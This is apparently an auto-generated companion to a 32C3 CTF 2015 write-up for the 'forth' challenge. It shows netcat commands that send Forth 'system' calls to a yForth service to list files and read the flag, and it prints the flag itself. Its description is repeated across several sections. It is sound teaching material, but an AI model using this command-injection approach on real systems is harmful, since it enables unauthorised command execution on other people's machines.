# 32C3 CTF 2015 : forth

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-9A00CD262637E2BB`
> Repository: ctfs/write-ups-2015
> Original path: 32c3-ctf-2015/pwn/forth-150/README.md
> Source: https://github.com/ctfs/write-ups-2015/blob/172d7cf5cfc238804e127e299868365bec1c19ee/32c3-ctf-2015/pwn/forth-150/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `general`
**Platform:** 32 C 3 CTF 2015
**Difficulty:** 

## Description

by polym Connecting to the services with nc yields some important information about what type of service we are dealing with: Seems like yForth is an interpreter for the Forth language. Our ultimate goal is to execute commands on the machine, so we search for execute command forth to find a rosetta link that explains and lists how to execute commands in different languages, including the Forth language: s" ls" system Testing this yields in an output of ls on the 32c3 server: We just have to read the flag: PS: We can also read the contents of README.gpl and run.sh to see how the challenge is executed to test it locally:

## Concept

by polym Connecting to the services with nc yields some important information about what type of service we are dealing with: Seems like yForth is an interpreter for the Forth language. Our ultimate goal is to execute commands on the machine, so we search for execute command forth to find a rosetta link that explains and lists how to execute commands in different languages, including the Forth language: s" ls" system Testing this yields in an output of ls on the 32c3 server: We just have to read the flag: PS: We can also read the contents of README.gpl and run.sh to see how the challenge is executed to test it locally:

## Objective

Reproduce the documented solution for 32C3 CTF 2015 : forth and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Write-up
- Write-up (command 2)
- Write-up (command 3)

## Tools

netcat, socat

## Phases

### analysis: Write-up

by polym Connecting to the services with nc yields some important information about what type of service we are dealing with: Seems like yForth is an interpreter for the Forth language. Our ultimate goal is to execute commands on the machine, so we search for execute command forth to find a rosetta link that explains and lists how to execute commands in different languages, including the Forth language: s" ls" system Testing this yields in an output of ls on the 32c3 server: We just have to read

```bash
nc {target_ip} 1024
yForth? v0.2  Copyright (C) 2012  Luca Padovani
This program comes with ABSOLUTELY NO WARRANTY.
This is free software, and you are welcome to redistribute it
under certain conditions; see LICENSE for details.
s
[s] error(2): unknown word.
```

**Expected:** output of ls on the 32c3 server: We just have to read the flag: PS: We can also read the contents of README.

### analysis: Write-up (command 2)

by polym Connecting to the services with nc yields some important information about what type of service we are dealing with: Seems like yForth is an interpreter for the Forth language. Our ultimate goal is to execute commands on the machine, so we search for execute command forth to find a rosetta link that explains and lists how to execute commands in different languages, including the Forth language: s" ls" system Testing this yields in an output of ls on the 32c3 server: We just have to read

```bash
echo 's" ls" system' | nc {target_ip} 1024
yForth? v0.2  Copyright (C) 2012  Luca Padovani
This program comes with ABSOLUTELY NO WARRANTY.
This is free software, and you are welcome to redistribute it
under certain conditions; see LICENSE for details.
flag.txt  README.gpl  run.sh  yforth
ok
```

**Expected:** output of ls on the 32c3 server: We just have to read the flag: PS: We can also read the contents of README.

### analysis: Write-up (command 3)

by polym Connecting to the services with nc yields some important information about what type of service we are dealing with: Seems like yForth is an interpreter for the Forth language. Our ultimate goal is to execute commands on the machine, so we search for execute command forth to find a rosetta link that explains and lists how to execute commands in different languages, including the Forth language: s" ls" system Testing this yields in an output of ls on the 32c3 server: We just have to read

```bash
echo 's" cat flag.txt" system' | nc {target_ip} 1024 | tail -n+5
32C3_a8cfc6174adcb39b8d6dc361e888f17b
ok
```

**Expected:** output of ls on the 32c3 server: We just have to read the flag: PS: We can also read the contents of README.

## Source

- Repository: `ctfs/write-ups-2015`
- Path: `32c3-ctf-2015/pwn/forth-150/README.md`
- Commit: `172d7cf5cfc238804e127e299868365bec1c19ee`
- URL: https://github.com/ctfs/write-ups-2015/blob/172d7cf5cfc238804e127e299868365bec1c19ee/32c3-ctf-2015/pwn/forth-150/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
